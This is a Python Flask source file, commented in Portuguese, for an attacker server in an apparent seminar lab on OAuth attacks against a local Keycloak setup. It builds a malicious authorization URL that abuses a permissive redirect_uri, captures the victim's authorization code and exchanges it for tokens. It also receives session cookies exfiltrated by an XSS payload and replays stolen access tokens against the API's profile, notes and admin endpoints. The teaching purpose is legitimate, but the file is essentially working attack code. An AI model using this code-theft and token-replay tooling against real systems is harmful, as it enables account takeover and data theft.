"""Servidor do atacante, usado nas demonstrações de ataque do seminário.

Roda em http://localhost:6666, sob o controle total do "atacante" (mallory).
Automatiza os dois ataques que dependem de requisições HTTP:

  /redirect-uri  (Ataque 2: redirect_uri permissivo)
      Gera a URL de autorização maliciosa, apontando para este servidor, e recebe
      o authorization code roubado em /steal/code, trocando-o pelos tokens da vítima.

  /collect       (Ataque 3: vazamento de token via XSS)
      Recebe o cookie de sessão exfiltrado pelo payload de XSS injetado em
      client-app:/search (modo vulnerable) e usa o access_token contra a resource-api.

Os ataques 1 (ausência de state) e 4 (escopos excessivos) são demonstrados manualmente
com o navegador e o Burp Suite -- ver docs/04 e docs/07 -- porque dependem de interceptar
o tráfego do PRÓPRIO atacante, e não de uma chamada HTTP automatizável.
"""
import json
import os
import time
from urllib.parse import urlencode

import requests
from flask import Flask, redirect, render_template, request

KC_PUBLIC = os.environ.get("KEYCLOAK_PUBLIC_URL", "http://localhost:8080")
KC_INTERNAL = os.environ.get("KEYCLOAK_INTERNAL_URL", "http://keycloak:8080")
REALM = os.environ.get("KEYCLOAK_REALM", "seminario")
API_URL = os.environ.get("API_URL", "http://resource-api:5001")
MY_BASE = os.environ.get("ATTACKER_BASE_URL", "http://localhost:6666")
VULNERABLE_CLIENT = "webapp-vulnerable"

oidc = f"/realms/{REALM}/protocol/openid-connect"
AUTH_URL = f"{KC_PUBLIC}{oidc}/auth"
TOKEN_URL = f"{KC_INTERNAL}{oidc}/token"

app = Flask(__name__)
LOOT = []   # tudo que o "ataque" captura, só para exibir no dashboard


def log_loot(kind, **fields):
    LOOT.insert(0, {"kind": kind, "time": time.strftime("%H:%M:%S"), **fields})


# --------------------------------------------------------------------- painel
@app.get("/")
def index():
    return render_template("index.html", loot=LOOT, base=MY_BASE, api_url=API_URL)


@app.post("/loot/clear")
def clear():
    LOOT.clear()
    return redirect("/")


# ------------------------------------------- Ataque 2: redirect_uri permissivo
@app.get("/redirect-uri")
def redirect_uri_attack():
    """Monta a URL que o atacante envia para a vítima (ex.: por e-mail ou chat).

    Explora: o client `webapp-vulnerable` aceita QUALQUER redirect_uri que comece
    com http://localhost: (wildcard de porta e caminho) e não exige PKCE. Então o
    atacante pode usar seu PRÓPRIO redirect_uri (este servidor) em vez do
    legítimo (localhost:5000/callback). Se a vítima já tem sessão ativa no
    Keycloak (SSO), basta um clique: nenhuma senha é digitada.
    """
    evil = {
        "client_id": VULNERABLE_CLIENT,
        "response_type": "code",
        "redirect_uri": f"{MY_BASE}/steal/code",     # [ATAQUE] não é o redirect_uri legítimo
        "scope": "openid profile email api:read api:write api:admin",
        # sem state, sem code_challenge: o client vulnerable não exige nenhum dos dois
    }
    evil_url = f"{AUTH_URL}?{urlencode(evil)}"
    return render_template("redirect_uri.html", evil_url=evil_url, my_base=MY_BASE)


@app.get("/steal/code")
def steal_code():
    """A vítima (ou seu navegador) chega aqui depois de autenticar no Keycloak.
    O authorization code vem na query string -- já é o suficiente para o ataque."""
    code = request.args.get("code")
    error = request.args.get("error")
    if error:
        log_loot("redirect_uri", status="erro no Keycloak", detail=error)
        return render_template("stolen.html", ok=False, detail=error)
    if not code:
        return render_template("stolen.html", ok=False, detail="Nenhum 'code' na URL")

    log_loot("redirect_uri", status="code capturado", code=code[:12] + "...")

    # Troca o code por tokens. Client público (sem secret) + sem PKCE = basta isso.
    form = {
        "grant_type": "authorization_code",
        "code": code,
        "redirect_uri": f"{MY_BASE}/steal/code",   # tem que ser idêntico ao usado no /auth
        "client_id": VULNERABLE_CLIENT,
    }
    try:
        resp = requests.post(TOKEN_URL, data=form, timeout=10)
    except requests.RequestException as e:
        log_loot("redirect_uri", status="falha ao contatar o Keycloak", detail=str(e))
        return render_template("stolen.html", ok=False, detail=str(e))

    if resp.status_code != 200:
        log_loot("redirect_uri", status="troca recusada", detail=resp.text[:300])
        return render_template("stolen.html", ok=False, detail=resp.text)

    tok = resp.json()
    log_loot("redirect_uri", status="TOKENS ROUBADOS", access_token=tok.get("access_token"),
             scope=tok.get("scope"))
    return render_template("stolen.html", ok=True, token=tok.get("access_token"),
                           scope=tok.get("scope"))


# --------------------------------------------- Ataque 3: vazamento de token (XSS)
@app.get("/collect")
def collect():
    """O payload de XSS injetado em client-app:/search envia o cookie para cá.
    Em requisição real (cross-origin), o navegador acrescenta sozinho a origem
    em `document.referrer`; aqui também aceitamos tudo via querystring `data`."""
    raw = request.args.get("data", "")
    log_loot("xss", status="cookie exfiltrado", payload=raw[:500])
    return ("", 204)   # resposta "muda": a vítima não percebe nada na tela


@app.get("/replay")
def replay():
    """Usa um access_token roubado (parâmetro `token`) direto contra a resource-api,
    para provar que ele realmente funciona nas mãos do atacante."""
    token = request.args.get("token", "")
    if not token:
        return render_template("replay.html", results=None)
    results = []
    for method, path, body in (
        ("GET", "/api/profile", None),
        ("GET", "/api/notes", None),
        ("POST", "/api/notes", {"text": "nota criada pelo ATACANTE via token roubado"}),
        ("GET", "/api/admin/users", None),
    ):
        try:
            r = requests.request(method, f"{API_URL}{path}", json=body, timeout=10,
                                 headers={"Authorization": f"Bearer {token}"})
            results.append((method, path, r.status_code, r.text[:300]))
        except requests.RequestException as e:
            results.append((method, path, "erro", str(e)))
    log_loot("replay", status="token reutilizado contra a API", n=len(results))
    return render_template("replay.html", results=results, token=token)


@app.get("/health")
def health():
    return {"status": "ok"}


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=6666)